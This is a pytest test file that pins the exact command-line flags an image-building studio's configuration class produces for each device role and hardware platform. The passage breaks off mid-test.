"""Golden ImageConfig.to_cli_args() translations for EVERY role x platform.

The Studio's all-options-in-all-menus contract: each documented role builds through
the right builder script with exactly the flags that builder parses. Pure-core tests —
no Qt required.
"""
import getpass
import json
import os
import re

import pytest

from hugmesh_studio.core.config import (
    field_in_scope,
    BUILDER_SCRIPTS,
    COMPRESS_LEVEL_CHOICES,
    COMPRESS_LEVEL_DEFAULT,
    DESKTOP_ROLES,
    ENV_CHOICES,
    FLAVOR_MEDIA_PLATFORMS,
    GPU_DRIVER_ALIASES,
    GPU_DRIVER_CHOICES,
    HOME_DESKTOP_FIELDS,
    Domain,
    ImageConfig,
    INFRA_SERVICES_CHOICES,
    MODE_DEFAULT_ROLE,
    MODE_SKIPPED_PAGES,
    NODE_ROLES,
    NON_ARGV_FIELDS,
    OPTIONAL_SERVICES_BY_PLATFORM,
    PLATFORM_FIELD_SUPPORT,
    ROLE_CHOICES,
    SECRET_FIELDS,
    SERVICES_ALL,
    SERVICES_NONE,
    THEME_FIELDS,
    UNAFFILIATED_ROLE,
    User,
    WIZARD_PAGE_SLUGS,
    X86_CLIENT_ROLES,
    X86_NODE_ROLES,
    RPI_BOARDS,
    RPI_NODE_BOARDS,
    branding_allowed,
    clear_role_class_fields,
    cluster_identity_applies,
    enter_mesh_defaults,
    home_options_allowed,
    image_class,
    rpi_boards_for_role,
    strip_platform_unsupported,
    tailnet_sso_visible,
    unaffiliated_image,
)


# The invariant x86 tail (script defaults made explicit by to_cli_args).
# `--cached` (not `--uncached`) since ask 13 flipped ImageConfig.cached to True; the two
# all-platform members of that ask, --compress and --resume, ride ALL_TAIL below because
# every builder parses them.
X86_TAIL_BASE = ["--snort", "--installer-ui", "all", "--cached", "--live-toram"]
# bundle_source is a mode-aware tri-state (#521): its Default resolves ON for a standalone
# image and OFF otherwise. A standalone image carries --bundle-source; a cloud/mesh
# desktop-class image carries --no-bundle-source; a mesh NODE carries neither, so the
# builder's own `[ -z "${BUNDLE_SOURCE}" ]` sentinel picks false there.
X86_TAIL = [*X86_TAIL_BASE, "--bundle-source"]
X86_CLOUD_TAIL = [*X86_TAIL_BASE, "--no-bundle-source"]
X86_NODE_TAIL = X86_TAIL_BASE

# The invariant ALL-PLATFORM tail. ask 13, verbatim: "cached iso, live iso, bundle,
# compress and resume should all be default on". compress and resume are the two that are
# not x86-only, so every platform's golden argv now ends with them. Emitted LAST by
# to_cli_args on every builder (_x86_args tail and _arm_common_args tail alike).
ALL_TAIL = ["--compress", "--resume"]

# The default --local-user every x86 argv carries: the INVOKING user, derived here
# INDEPENDENTLY of config.default_local_user() (same getpass call, different site) so
# the golden lists still pin the emission rather than echo the implementation. Was the
# literal "alex" — an operator name baked into the goldens, incidental to what these
# tests assert. FOLDED into a legal login the same way (lowercase, [a-z0-9_-] only, no
# leading digit or dash, 32 chars, else "user"): an account like "Alex" or "jane.doe"
# is not a login the image can carry (tests/test_default_local_user.py).
DEFAULT_LOCAL_USER = (re.sub(r"^[^a-z_]+", "", re.sub(r"[^a-z0-9_-]", "",
                                                     getpass.getuser().strip().lower()))[:32]
                      or "user")


def pairs(args):
    """value-flag pairs for order-insensitive assertions."""
    return list(zip(args, args[1:]))


# ---- catalog sanity ---------------------------------------------------------

def test_role_catalog_covers_every_documented_role():
    flat = {(r, p) for roles in ROLE_CHOICES.values() for r, plats, _ in roles for p in plats}
    # SERVER/cluster
    for r in ("pki", "backend", "frontend", "backend-gpu", "omnibus", "edge-ai"):
        assert (r, "x86") in flat
    for r in ("pki", "backend", "frontend"):
        assert (r, "rpi5") in flat
    assert ("rpi5-desktop", "rpi5") in flat
    # CLIENT
    for r in ("laptop", "chromebook", "desktop"):
        assert (r, "x86") in flat
    assert ("frite", "frite") in flat
    # STANDALONE
    assert ("standalone-thin", "x86") in flat and ("standalone-thick", "x86") in flat
    # PLAIN-GENTOO arms: the unaffiliated x86 desktop + the rpi5 generic arm64 server
    assert ("standalone-unaffiliated", "x86") in flat
    assert ("generic", "rpi5") in flat
    # JETSON (EXPERIMENTAL). `full` and `gpu-host` are GONE as separate ids — they
    # were the omnibus and backend-gpu roles under two more names (the builder's own
    # comments said so), and both spellings remain accepted on its CLI forever.
    for r in ("edge-ai", "omnibus", "backend-gpu", "jetson-desktop"):
        assert (r, "jetson") in flat
    assert ("full", "jetson") not in flat and ("gpu-host", "jetson") not in flat


def test_mode_defaults_stay_in_catalog():
    for mode, role in MODE_DEFAULT_ROLE.items():
        assert role in {r for r, _, _ in ROLE_CHOICES[mode]}


def test_mode_skipped_pages_match_the_page_catalog():
    """The wizard's mode-gated page flow (Qt-free contract): one skip set per mode,
    every slug real, standalone skipping the whole admin/mesh plane (the shortest
    path to the plain/unaffiliated desktop) — and no mode may skip a structural page."""
    assert set(MODE_SKIPPED_PAGES) == set(MODE_DEFAULT_ROLE)
    for slugs in MODE_SKIPPED_PAGES.values():
        assert set(slugs) <= set(WIZARD_PAGE_SLUGS)
    # "idp" (the mesh-node IdP picker, I6) is a NODE-plane page: both non-node
    # modes skip it statically so their flows stay byte-identical.
    #
    # ASKS 19/20 put a CHOICE screen in front of each superadmin table. Both are MESH
    # ONLY: standalone has no admin plane at all (so it skips choice AND table), and a
    # cloud client's Domains/Users tables are unconditional — its --domains tie is the
    # point of the image — so it skips only the choices, never the tables.
    # "vault" (the mesh secrets store, #224): standalone skips it statically. Cloud
    # visits it for its Base CA certificates list only (#588: a client build bakes
    # each listed CA as --trust-ca; VaultPage hides the Vault address half there).
    # "domain_services" (#495, the per-domain Services step) rides with "domains": a
    # standalone build has no admin plane at all, so it skips the table AND the step
    # that configures each of that table's rows. Cloud keeps BOTH — its --domains tie
    # is the point of the image, and the domain it carries is exactly the one whose
    # services the operator must answer for.
    assert MODE_SKIPPED_PAGES["standalone"] == ("idp", "worklist", "keyzip",
                                                "domains_choice", "domains",
                                                "domain_services", "domain_ca_keys",
                                                "users_choice", "users", "vault")
    # "domain_ca_keys" (the Domain CA keys step) is mesh-only: the KEYS sticks it
    # fills are a mesh's, and a cloud client takes trust from its stick's certs/.
    assert MODE_SKIPPED_PAGES["cloud"] == ("idp", "worklist",
                                           "domains_choice", "users_choice",
                                           "domain_ca_keys")
    assert "domain_ca_keys" not in MODE_SKIPPED_PAGES["mesh"]
    for slug in ("domains", "domain_services", "users"):
        assert slug not in MODE_SKIPPED_PAGES["cloud"], (
            f"cloud must keep its {slug} table — the FD-08 --domains/--person-role tie "
            "is what the client image is built around")
    # ...and mesh sees BOTH choice screens (its tables are gated behind them at RUNTIME,
    # by DomainsPage/UsersPage.applies_to, not by this static map).
    for slug in ("domains_choice", "users_choice", "domains", "domain_services",
                 "users"):
        assert slug not in MODE_SKIPPED_PAGES["mesh"]
    assert "idp" in MODE_SKIPPED_PAGES["cloud"]
    assert "idp" not in MODE_SKIPPED_PAGES["mesh"]
    assert "vault" not in MODE_SKIPPED_PAGES["mesh"]
    # ASK 22 split the terminal pair in three (review -> launch -> progress). "launch"
    # is the explicit continue-the-build gate: no mode may statically skip it, or the
    # flow would dispatch on arrival again — the thing the page exists to stop.
    assert "launch" in WIZARD_PAGE_SLUGS
    assert all("launch" not in slugs for slugs in MODE_SKIPPED_PAGES.values())
    # 'role' is no longer universally structural — mesh skips it (the WorklistPage owns
    # role x platform there); welcome/mode/build stay structural in every mode.
    for structural in ("welcome", "mode", "build"):
        assert all(structural not in slugs for slugs in MODE_SKIPPED_PAGES.values())


@pytest.mark.parametrize("platform,script", sorted(BUILDER_SCRIPTS.items()))
def test_builder_script_per_platform(platform, script):
    assert ImageConfig(platform=platform).builder_script == script


def test_unknown_platform_rejected():
    with pytest.raises(ValueError):
        ImageConfig(platform="amiga").to_cli_args()
    with pytest.raises(ValueError):
        _ = ImageConfig(platform="amiga").builder_script


# ---- x86: every role --------------------------------------------------------

@pytest.mark.parametrize("role", ["standalone-thin", "standalone-thick"])
def test_x86_standalone_roles_golden(role):
    args = ImageConfig(mode="standalone", role=role, platform="x86").to_cli_args()
    assert args == ["--role", role, "--env", "test", "--local-user", DEFAULT_LOCAL_USER,
                    "--no-tailscale", "--no-sso", *X86_TAIL, *ALL_TAIL]


# ---- x86: the UNAFFILIATED plain-Gentoo desktop -------------------------------
# The builder's role arm PRESETS everything (neutral gentoo identity, no bundled
# source, no mesh/SSO) and HARD-ERRORS on any affiliation flag — the Studio emits
# the bare role + generic options only, and raises the same conflicts loudly.

def test_x86_standalone_unaffiliated_golden():
    args = ImageConfig(mode="standalone", role="standalone-unaffiliated", platform="x86",
                       bundle_source=False).to_cli_args()
    assert args == ["--role", "standalone-unaffiliated", "--env", "test",
                    "--local-user", DEFAULT_LOCAL_USER,
                    "--snort", "--installer-ui", "all", "--cached", "--live-toram",
                    *ALL_TAIL]


def test_x86_unaffiliated_never_emits_affiliation_flags():
    """Mirror of test_rpi5_never_emits_x86_only_flags: generic options flow through,
    every affiliation flag (a builder hard-conflict) is absent.

    The LOOK flags (--theme/--wallpaper/…) are DELIBERATELY not in this list any more —
    2026-08-26 split them out of the conflict (see _check_unaffiliated_conflicts and
    build-x86-host-stage4.sh:1531-1536: a brand is an affiliation, a wallpaper is not).
    They are unset on this config so they would be absent either way, which is exactly
    why asserting them here would be a vacuous restatement of the OLD contract.
    test_x86_unaffiliated_look_fields_are_allowed_and_emitted pins the new one."""
    args = ImageConfig(mode="standalone", role="standalone-unaffiliated", platform="x86",
                       bundle_source=False, gpu_driver="nvidia", encrypt_root=True,
                       luks_pass="sekrit", unlock_keyfile="boot", unlock_yubikey="login",
                       compress=True, resume=True).to_cli_args()
    for flag in ("--brand", "--brand-title", "--org",
                 "--brand-logo", "--brand-locked",
                 "--bundle-source", "--no-bundle-source", "--home-seed-code",
                 "--with-tailscale", "--no-tailscale", "--with-sso", "--no-sso",
                 "--person-role", "--domains"):
        assert flag not in args
    p = pairs(args)
    assert ("--role", "standalone-unaffiliated") in p
    assert ("--gpu-driver", "nvidia") in p
    assert "--encrypt-root" in args
    assert ("--luks-pass", "sekrit") in p
    assert ("--unlock-keyfile", "boot") in p and ("--unlock-yubikey", "login") in p
    assert "--compress" in args and "--resume" in args


# The IDENTITY half of the 2026-08-26 identity/look split. Every entry here is a field
# whose presence declares an AFFILIATION, which is the one thing the unaffiliated role is
# defined by not having — so Studio raises with the same contract as
# build-x86-host-stage4.sh:1527-1536. The LOOK half moved to the test below; keeping BOTH
# directions is the point (a conflict test that only proves the allowed direction would
# pass just as happily with the whole check deleted).
UNAFFILIATED_IDENTITY_CONFLICTS = [
    {"brand": "acme"},
    {"brand_title": "Acme"},
    {"org": "Acme-Org"},
    {"brand": "gentoo"},              # even the neutral id: the builder forces it ITSELF
    {"brand_logo": "logo.png"},       # a logo IS an organization's mark
    {"brand_locked": True},           # locks a brand this image does not have
    {"home_seed_code": "repos"},
    {"tailscale": True},
    {"sso": True},
    {"mode": "cloud"},                # would emit --person-role/--domains
    {"mode": "mesh"},
]

# The LOOK half: desktop APPEARANCE, which carries no identity. Flag names paired with
# the field so the test asserts the value really reaches argv — the split would be
# worthless if the ValueError were merely traded for a silent drop. It is not: _x86_args
# emits this block OUTSIDE the `if not unaffiliated:` brand-plane gate, so removing the
# conflict is all that was needed.
UNAFFILIATED_LOOK_ALLOWED = [
    ("theme", "dark", "--theme"),
    ("branding_dir", "/tmp/brand", "--branding-dir"),
    ("wallpaper", "wp.png", "--wallpaper"),
    ("grub_background", "g.png", "--grub-background"),
    ("grub_theme", "/tmp/grub-theme", "--grub-theme"),
    ("login_background", "l.png", "--login-background"),
    ("accent_color", "#123456", "--accent-color"),
    ("color_scheme", "dark", "--color-scheme"),
]


@pytest.mark.parametrize("conflict", UNAFFILIATED_IDENTITY_CONFLICTS)
def test_x86_unaffiliated_conflicting_fields_raise(conflict):
    kw = dict(mode="standalone", role="standalone-unaffiliated", platform="x86",
              bundle_source=False)
    kw.update(conflict)
    with pytest.raises(ValueError, match="unaffiliated"):
        ImageConfig(**kw).to_cli_args()


@pytest.mark.parametrize("field,value,flag", UNAFFILIATED_LOOK_ALLOWED)
def test_x86_unaffiliated_look_fields_are_allowed_and_emitted(field, value, flag):
    """DECISION of 2026-08-26 — "split identity from look". The operator asked for "the
    menu for adding the themes as in the branded images" on their standalone-unaffiliated
    x86 image (session 20260826-151356-64070a). A theme is not an affiliation, so it must
    (a) NOT raise and (b) actually reach the builder — mirroring the same split landing at
    build-x86-host-stage4.sh:1531-1536, where these eight flags come out of the
    hard-conflict `if` while --brand-logo/--brand-locked stay in it."""
    kw = dict(mode="standalone", role="standalone-unaffiliated", platform="x86",
              bundle_source=False)
    kw[field] = value
    args = ImageConfig(**kw).to_cli_args()          # must not raise
    assert (flag, value) in pairs(args), f"{flag} was accepted but silently dropped"
    # ...and the brand plane is STILL suppressed: look without identity.
    for identity_flag in ("--brand", "--brand-title", "--org", "--brand-logo",
                          "--brand-locked"):
        assert identity_flag not in args


def test_x86_unaffiliated_look_and_identity_split_covers_every_branding_field():
    """Anti-staleness guard. THEME_FIELDS is exactly the ten-field family the old single
    "branding assets" conflict lumped together (theme/branding_dir/wallpaper/
    grub_background/grub_theme/login_background/brand_logo/accent_color/color_scheme/
    brand_locked). Every one of them must still be CLASSIFIED by the split — identity
    (raises) or look (emitted) — so a field added to the family later cannot land in
    neither list and quietly go untested in both directions."""
    classified = ({next(iter(c)) for c in UNAFFILIATED_IDENTITY_CONFLICTS}
                  | {f for f, _, _ in UNAFFILIATED_LOOK_ALLOWED})
    missing = set(THEME_FIELDS) - classified
    assert not missing, f"branding field(s) in neither the identity nor the look list: {missing}"
    # and the two halves are disjoint — a field cannot be both forbidden and emitted
    assert not ({next(iter(c)) for c in UNAFFILIATED_IDENTITY_CONFLICTS}
                & {f for f, _, _ in UNAFFILIATED_LOOK_ALLOWED})


def test_x86_unaffiliated_bundle_source_default_is_normalized_not_a_conflict():
    """An explicit bundle_source=True left over from a branded standalone image must
    NOT raise — it is normalized like the wizard does on
    role selection: the argv carries NEITHER --bundle-source NOR --no-bundle-source
    (the role presets no-bundled-source builder-side; only an EXPLICIT
    --bundle-source flag errors there)."""
    args = ImageConfig(mode="standalone", role="standalone-unaffiliated",
                       platform="x86", bundle_source=True).to_cli_args()
    assert "--bundle-source" not in args
    assert "--no-bundle-source" not in args


def test_x86_unaffiliated_generic_iso_knobs_flow_through():
    """The BuildPage's generic knobs (img-size / cached / live-toram) and the proxy
    stack are NOT affiliation — they flow through on the unaffiliated role while the
    bundle-source pair stays suppressed."""
    args = ImageConfig(mode="standalone", role="standalone-unaffiliated", platform="x86",
                       bundle_source=False, img_size=9216, cached=True, live_toram=False,
                       proxy_stack="off").to_cli_args()
    assert ("--img-size", "9216") in pairs(args)
    assert "--cached" in args and "--no-live-toram" in args
    assert "--no-proxy-stack" in args
    assert "--bundle-source" not in args and "--no-bundle-source" not in args


def test_unaffiliated_image_is_the_one_spelling_of_the_axis():
    """The contract gui/pages/branding.py:132 filed for the config lane. BOTH spellings
    must answer True — the dedicated role id and the composable --unaffiliated flag (G22)
    — because _x86_args now DELEGATES its brand-plane suppression to this predicate, so a
    page gating on it and the emitter deciding on it can no longer disagree (the asymmetry
    branding.py records: role="standalone-thick", unaffiliated=True rendered a live
    branding page for a config whose to_cli_args() raises)."""
    assert unaffiliated_image(ImageConfig(mode="standalone", role=UNAFFILIATED_ROLE,
                                          platform="x86", bundle_source=False))
    assert unaffiliated_image(ImageConfig(mode="standalone", role="standalone-thick",
                                          platform="x86", unaffiliated=True))
    assert not unaffiliated_image(ImageConfig(mode="standalone", role="standalone-thick",
                                              platform="x86"))
    # and the delegation is live: the identity conflict fires through the composable flag
    with pytest.raises(ValueError, match="unaffiliated"):
        ImageConfig(mode="standalone", role="standalone-thick", platform="x86",
                    bundle_source=False, unaffiliated=True, brand_logo="logo.png").to_cli_args()
    # ...while a LOOK field on that same composable spelling is emitted, not refused
    args = ImageConfig(mode="standalone", role="standalone-thick", platform="x86",
                       bundle_source=False, unaffiliated=True, theme="dark").to_cli_args()
    assert ("--theme", "dark") in pairs(args) and "--unaffiliated" in args


def test_unaffiliated_role_constant_matches_catalog():
    assert UNAFFILIATED_ROLE == "standalone-unaffiliated"
    assert UNAFFILIATED_ROLE in {r for r, _, _ in ROLE_CHOICES["standalone"]}


@pytest.mark.parametrize("role", ["laptop", "chromebook", "desktop"])
def test_x86_client_roles_golden(role):
    args = ImageConfig(mode="cloud", role=role, platform="x86",
                       tailscale=True, sso=True).to_cli_args()
    assert args == ["--role", role, "--env", "test", "--local-user", DEFAULT_LOCAL_USER,
                    "--with-tailscale", "--with-sso", "--person-role", "user", *X86_CLOUD_TAIL, *ALL_TAIL]


# ---- Chromebook: a coreboot/UEFI laptop-class DESKTOP image (ADR-16) ----------
# The chromebook role is a person-device DESKTOP (X86_CLIENT_ROLES/DESKTOP_ROLES),
# surfaced as a first-class desktop selection in BOTH cloud (tailnet + SSO) and
# standalone (no mesh/SSO) modes. It must never be misclassified as a node.

def test_chromebook_is_desktop_class_not_a_node():
    assert "chromebook" in X86_CLIENT_ROLES
    assert "chromebook" in DESKTOP_ROLES and "chromebook" not in NODE_ROLES
    assert image_class("cloud", "chromebook") == "desktop"
    assert image_class("standalone", "chromebook") == "desktop"


def test_chromebook_selectable_in_cloud_and_standalone_catalog():
    """Discoverability: chromebook is a labelled desktop choice in BOTH modes."""
    for mode in ("cloud", "standalone"):
        entry = [(r, plats, label) for r, plats, label in ROLE_CHOICES[mode] if r == "chromebook"]
        assert entry, f"chromebook missing from ROLE_CHOICES[{mode!r}]"
        (_r, plats, label) = entry[0]
        assert plats == ("x86",)
        # the label must say WHAT it is (coreboot/UEFI Chromebook desktop), not the old
        # opaque "Chromebook client" — the discoverability + labelling ask.
        assert "Chromebook desktop" in label and "coreboot" in label


def test_x86_chromebook_standalone_golden():
    """Standalone posture: no mesh/SSO plane, plain coreboot/UEFI laptop image. The
    builder accepts --role chromebook with --no-tailscale/--no-sso (verified against
    build-x86-host-stage4.sh --print-plan in the build-matrix GUI channel)."""
    args = ImageConfig(mode="standalone", role="chromebook", platform="x86").to_cli_args()
    assert args == ["--role", "chromebook", "--env", "test", "--local-user", DEFAULT_LOCAL_USER,
                    "--no-tailscale", "--no-sso", *X86_TAIL, *ALL_TAIL]


# ---- Raspberry Pi board-per-role-class: rpi3 is desktop-only (1GB RAM) ---------
# build-rpi5-stage4.sh hard-errors a non-desktop role on --board rpi3, so the GUI /
# menu / catalog must never OFFER rpi3 for a node role — the selection layer mirrors
# the builder's contract so a pick can't dead-end (honesty rule).

def test_rpi_boards_for_role_gates_rpi3_to_desktop():
    # desktop-class rpi5 role -> every board incl. rpi3
    assert rpi_boards_for_role("rpi5-desktop") == RPI_BOARDS
    assert "rpi3" in rpi_boards_for_role("rpi5-desktop")
    # node/appliance rpi5 roles -> rpi5/rpi4 ONLY (rpi3 excluded)
    for node_role in ("pki", "backend", "frontend", "generic"):
        boards = rpi_boards_for_role(node_role)
        assert boards == RPI_NODE_BOARDS
        assert "rpi3" not in boards


def _load_emit_image_catalog():
    """Import scripts/emit-image-catalog.py (dashed filename) and return its module."""
    import importlib.util
    import os

    here = os.path.dirname(os.path.abspath(__file__))
    gen_root = os.path.dirname(os.path.dirname(here))       # studio/tests -> repo root
    path = os.path.join(gen_root, "scripts", "emit-image-catalog.py")
    spec = importlib.util.spec_from_file_location("_emit_image_catalog", path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod, gen_root


def _node_roles_offering_rpi3(catalog: dict) -> list[tuple]:
    """(mode, role, board_axis) for every NON-desktop catalog entry that offers rpi3."""
    offenders = []
    for mode, roles in catalog["roles"].items():
        for entry in roles:
            if entry["image_class"] == "desktop":
                continue
            for plat in entry["platforms"]:
                board = plat["axes"].get("board", [])
                if "rpi3" in board:
                    offenders.append((mode, entry["role"], board))
    return offenders


def test_image_catalog_never_offers_rpi3_for_a_node_role():
    """The machine-readable web/JOB catalog (docs/catalog/image-catalog.json) the admin-ui
    worklist multi-select consumes MUST mirror the GUI gating: rpi3 (1GB RAM, builder
    hard-errors a non-desktop role on --board rpi3) is desktop-only. A node role offering
    rpi3 in any menu is exactly the dead-end the honesty rule forbids."""
    emit, _ = _load_emit_image_catalog()
    catalog = emit.build_image_catalog()
    assert _node_roles_offering_rpi3(catalog) == []
    # the desktop rpi5 role still keeps rpi3 (the one role that may target it)
    desk = [e for e in catalog["roles"]["cloud"] if e["role"] == "rpi5-desktop"][0]
    rpi5_axis = [p for p in desk["platforms"] if p["platform"] == "rpi5"][0]
    assert "rpi3" in rpi5_axis["axes"]["board"]


def test_committed_image_catalog_matches_emitter_and_gates_rpi3():
    """The committed image-catalog.json is in sync with the emitter (drift guard) AND, as a
    belt-and-suspenders check on the artifact the web modal actually serves, carries no
    node-role rpi3 offer."""
    import os

    emit, gen_root = _load_emit_image_catalog()
    committed_path = os.path.join(gen_root, "docs", "catalog", "image-catalog.json")
    with open(committed_path, encoding="utf-8") as fh:
        committed = json.load(fh)
    assert committed == emit.build_image_catalog(), (
        "docs/catalog/image-catalog.json is stale — re-run scripts/emit-image-catalog.py")
    assert _node_roles_offering_rpi3(committed) == []


def test_rpi5_node_on_rpi4_is_a_real_buildable_cell():
    """A Raspberry Pi 4 backend NODE is an explicit, valid selection (board rpi4 +
    node role) — the surfacing the request asks for. Emits --role backend --board rpi4."""
    args = ImageConfig(mode="mesh", role="backend", platform="rpi5", board="rpi4",
                       tailscale=True).to_cli_args()
    assert args[:5] == ["--role", "backend", "--board", "rpi4", "--env"]


@pytest.mark.parametrize("role", ["pki", "backend", "frontend", "backend-gpu",
                                  "omnibus", "edge-ai"])
def test_x86_mesh_roles_golden(role):
    # G18: a mesh NODE role does NOT carry --person-role/--domains — the builder warns
    # + ignores them there (build-x86:1722-1724), so the Studio must not emit them.
    args = ImageConfig(mode="mesh", role=role, platform="x86",
                       tailscale=True, sso=True).to_cli_args()
    # WS-SUPER-B: every mesh image records its orchestration plane (derived
    # <brand>.internal). --superdomain rides the cluster/mesh identity block.
    assert args == ["--role", role, "--env", "test", "--local-user", DEFAULT_LOCAL_USER,
                    "--with-tailscale", "--with-sso",
                    "--superdomain", "hugmesh.internal", *X86_NODE_TAIL, *ALL_TAIL]
    assert "--person-role" not in args
    assert "--domains" not in args


def test_x86_mesh_node_never_emits_person_role_even_with_domains_and_users():
    # Even when the superadmin fills in domains/users (they go to the mesh manifest),
    # a NODE-role x86 image carries NO --person-role/--domains at build time (FD-08).
    from hugmesh_studio.core.config import Domain, User
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True, sso=True,
                       domains=[Domain(name="acme.example")],
                       users=[User(username="root", role="superadmin")]).to_cli_args()
    assert "--person-role" not in args and "--domains" not in args


# ---- mode-aware tailscale/sso tri-state (the PR #304 verify-pass defect) -------
# ImageConfig used to default tailscale/sso to a plain False while the mode-aware
# defaulting lived ONLY in NetworkPage.initializePage — so a mesh/cloud config JSON
# that simply OMITTED the keys printed --no-tailscale --no-sso (x86) / --skip-mesh
# (ARM): headless callers got a non-mesh mesh image. Now "" (never set) resolves to
# the MODE default at emission time; bools stay EXPLICIT (the GUI's checkboxes).

def test_mesh_and_cloud_configs_omitting_tailscale_sso_resolve_on():
    for mode, role in (("mesh", "omnibus"), ("cloud", "desktop")):
        args = ImageConfig(mode=mode, role=role, platform="x86").to_cli_args()
        assert "--with-tailscale" in args and "--with-sso" in args, (mode, role)
        assert "--no-tailscale" not in args and "--no-sso" not in args, (mode, role)


def test_standalone_config_omitting_tailscale_sso_resolves_off():
    args = ImageConfig(mode="standalone", role="standalone-thick", platform="x86").to_cli_args()
    assert "--no-tailscale" in args and "--no-sso" in args


def test_explicit_false_still_forces_no_flags_on_a_mesh_build():
    """The GUI contract: a user who UNCHECKS the box on a mesh build collects
    tailscale=False/sso=False (a plain bool, NetworkPage.validatePage) and must
    STILL get the explicit --no-* pair — False is NEVER 'leave the mode default'."""
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86",
                       tailscale=False, sso=False).to_cli_args()
    assert "--no-tailscale" in args and "--no-sso" in args
    assert "--with-tailscale" not in args and "--with-sso" not in args


def test_arm_mesh_config_omitting_tailscale_keeps_its_mesh():
    on = ImageConfig(mode="mesh", role="backend", platform="rpi5").to_cli_args()
    assert "--skip-mesh" not in on
    off = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=False).to_cli_args()
    assert "--skip-mesh" in off


def test_tailscale_sso_onoff_spellings_accepted():
    on = ImageConfig(mode="standalone", role="standalone-thick", platform="x86",
                     tailscale="on", sso="on").to_cli_args()
    assert "--with-tailscale" in on and "--with-sso" in on
    off = ImageConfig(mode="mesh", role="omnibus", platform="x86",
                      tailscale="off", sso="off").to_cli_args()
    assert "--no-tailscale" in off and "--no-sso" in off


@pytest.mark.parametrize("junk", ["yes", "1", "true", 1])
def test_tailscale_sso_junk_values_fail_closed(junk):
    """A typo like "yes" must never silently strip the mesh off (or bake it into)
    an image — both the emission path and the JSON-load path reject it."""
    with pytest.raises(ValueError, match="tailscale"):
        ImageConfig(mode="mesh", role="omnibus", platform="x86",
                    tailscale=junk).to_cli_args()
    with pytest.raises(ValueError, match="sso"):
        ImageConfig.from_dict({"mode": "mesh", "role": "omnibus", "platform": "x86",
                               "sso": junk})


def test_tailscale_sso_round_trip_preserves_never_set(tmp_path):
    """save()/load() must keep the '' sentinel (so the mode default keeps applying,
    even if the mode later changes) AND keep explicit bools explicit; the
    'on'/'off' spellings normalize to bools at load so the GUI's truthy checkbox
    seeding (NetworkPage.initializePage) can never misread a truthy 'off' string."""
    p = tmp_path / "roundtrip.json"
    never_set = ImageConfig(mode="mesh", role="omnibus", platform="x86")
    never_set.save(str(p))
    assert ImageConfig.load(str(p)).tailscale == ""
    explicit = ImageConfig(mode="mesh", role="omnibus", platform="x86",
                           tailscale=False, sso=True)
    explicit.save(str(p))
    reloaded = ImageConfig.load(str(p))
    assert reloaded.tailscale is False and reloaded.sso is True
    assert reloaded.to_cli_args() == explicit.to_cli_args()
    assert ImageConfig.from_dict({"tailscale": "off", "sso": "on"}).tailscale is False
    assert ImageConfig.from_dict({"tailscale": "off", "sso": "on"}).sso is True


def test_x86_client_desktop_weight_and_steam():
    args = ImageConfig(mode="cloud", role="laptop", platform="x86",
                       desktop="thin", steam="flatpak").to_cli_args()
    assert ("--desktop", "thin") in pairs(args)
    assert ("--steam", "flatpak") in pairs(args)


@pytest.mark.parametrize("role", ["laptop", "chromebook", "desktop"])
def test_x86_client_role_standalone_compose(role):
    # --standalone composes onto ANY x86 client role (not just the dedicated
    # standalone-thin/standalone-thick role ids, whose ROLE NAME itself sets
    # STANDALONE=true inside the builder's own role-switch) — the builder
    # already supports this (verified live); Studio must actually emit the
    # flag for it to reach the builder.
    args = ImageConfig(mode="cloud", role=role, platform="x86", standalone=True,
                       local_user="alice", local_pass="s3cret",
                       encrypt_root=True, luks_pass="hunter2").to_cli_args()
    assert "--standalone" in args
    assert "--encrypt-root" in args
    assert ("--luks-pass", "hunter2") in pairs(args)


def test_x86_optional_services_and_games():
    cfg = ImageConfig(mode="mesh", role="omnibus", platform="x86",
                      optional_services=["akkoma", "tuwunel", "phpbb", "games",
                                         "owncast", "tube", "character-studio"],
                      enable_games=True)
    args = cfg.to_cli_args()
    # SPACE-separated (one argv element): the builders word-split OPTIONAL_SERVICES
    # on IFS whitespace — a comma-joined value matches no slug, so every selected
    # service would be silently pruned by gate_optional_services().
    assert ("--optional-services",
            "akkoma tuwunel phpbb games owncast tube character-studio") in pairs(args)
    assert "--enable-games" in args


def test_x86_encryption_flags():
    args = ImageConfig(mode="standalone", role="standalone-thick",
                       encrypt_root=True, luks_pass="sekrit",
                       unlock_keyfile="boot", unlock_yubikey="login").to_cli_args()
    p = pairs(args)
    assert "--encrypt-root" in args
    assert ("--luks-pass", "sekrit") in p
    assert ("--unlock-keyfile", "boot") in p
    assert ("--unlock-yubikey", "login") in p


def test_x86_installer_ui_compress_resume():
    args = ImageConfig(installer_ui="ncurses", compress=True, resume=True).to_cli_args()
    assert ("--installer-ui", "ncurses") in pairs(args)
    assert "--compress" in args and "--resume" in args


# ---- #233: --compress-level, the xz preset --compress uses -----------------------

def test_compress_level_is_silent_at_the_builders_own_default():
    """9 is what all ten builders hardcoded before --compress-level existed, so a
    config that never touched the knob must emit the argv it always emitted — byte for
    byte. This is the property that lets the flag land without rewriting a single
    exact-argv expectation elsewhere in this file."""
    for platform, role in (("x86", "desktop"), ("rpi5", "rpi5-desktop"),
                           ("frite", "frite"), ("jetson", "edge-ai")):
        base = dict(mode="cloud", role=role, platform=platform)
        if platform == "jetson":
            base = dict(mode="mesh", role=role, platform=platform)
        plain = ImageConfig(**base).to_cli_args()
        explicit = ImageConfig(**base,
                               compress_level=COMPRESS_LEVEL_DEFAULT).to_cli_args()
        assert plain == explicit, platform
        assert "--compress-level" not in plain, platform


@pytest.mark.parametrize("platform,role", [
    ("x86", "desktop"), ("rpi5", "rpi5-desktop"), ("frite", "frite"),
    ("orangepi5", "orangepi5"), ("orangepizero2", "orangepizero2"),
    ("orangepizero2w", "orangepizero2w"), ("orangepizero3", "orangepizero3"),
    ("orangepi3-lts", "orangepi3-lts"), ("orangepi4-lts", "orangepi4-lts")])
def test_compress_level_emits_beside_compress_on_every_builder(platform, role):
    args = ImageConfig(mode="cloud", role=role, platform=platform,
                       compress=True, compress_level=1).to_cli_args()
    assert ("--compress-level", "1") in pairs(args)
    assert "--compress" in args


def test_compress_level_is_never_emitted_without_compress():
    """Every builder reads COMPRESS_LEVEL only inside its `if ${COMPRESS_IMG}` arm, so
    a level without --compress is a flag that cannot do anything. It is not emitted."""
    args = ImageConfig(mode="cloud", role="desktop", platform="x86",
